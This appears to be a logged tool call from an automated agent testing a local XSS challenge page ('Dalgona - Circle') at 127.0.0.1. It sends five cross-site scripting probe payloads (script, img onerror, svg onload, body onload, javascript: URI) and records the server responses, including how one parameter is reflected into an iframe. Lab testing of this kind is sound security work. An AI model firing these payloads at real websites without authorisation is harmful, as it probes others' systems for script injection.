# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Identifier**: page_xss_param_reflect_test
- **Call ID**: 3ENqgR1bMZFfruDMdGaJuZ3VBPk

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32807
concurrent: 5
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 8192
method: GET
paths: |-
    /page?url=<script>alert('XSS')</script>
    /page?input=<img src=x onerror=alert('XSS')>
    /page?q=<svg/onload=alert('XSS')>
    /page?search=javascript:alert('XSS')
    /page?id=<body onload=alert('XSS')>
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?id=<body onload=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [2/5] /page?input=<img src=x onerror=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [1/5] /page?url=<script>alert('XSS')</script> -> Status: 200, Size: 972 bytes
[info] [4/5] /page?search=javascript:alert('XSS') -> Status: 200, Size: 993 bytes
[info] [3/5] /page?q=<svg/onload=alert('XSS')> -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #5: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-385920829.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?id=<body onload=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?id=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?id=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
                                                                             ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #2 ---
Path: /page?input=<img src=x onerror=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?input=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?input=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
                                                                                      ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #1 ---
Path: /page?url=<script>alert('XSS')</script>
Status: 200
Size: 972 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 04:38:06 GMT
Content-Length: 972


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss2.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">

                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=url placeholder="Enter the URL you want to visit...">
                    <iframe src="scriptalert('XSS')/script"></iframe>
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  24 |                     <input type=text name=url placeholder="Enter the URL you want to visit...">
  25 >                     <iframe src="scriptalert('XSS')/script"></iframe>
                                                      ^~~~                  
  26 |                 </form>
  27 |             </div>
  28 |         </div>


--- Request #4 ---
Path: /page?search=javascript:alert('XSS')
Status: 200
Size: 993 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 04:38:06 GMT
Content-Length: 993


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss2.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">

                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_circle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=url placeholder="Enter the URL you want to visit...">
                    <iframe class="text-img" src=./static/img/head.png></iframe>
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?q=<svg/onload=alert('XSS')>
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 04:38:06 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?id=<body onload=alert('XSS')>                0        0         
[info] 2      /page?input=<img src=x onerror=alert('XSS')>       0        0         
[info] 1      /page?url=<script>alert('XSS')</script>            200      972       
[info] 4      /page?search=javascript:alert('XSS')               200      993       
[info] 3      /page?q=<svg/onload=alert('XSS')>                  500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
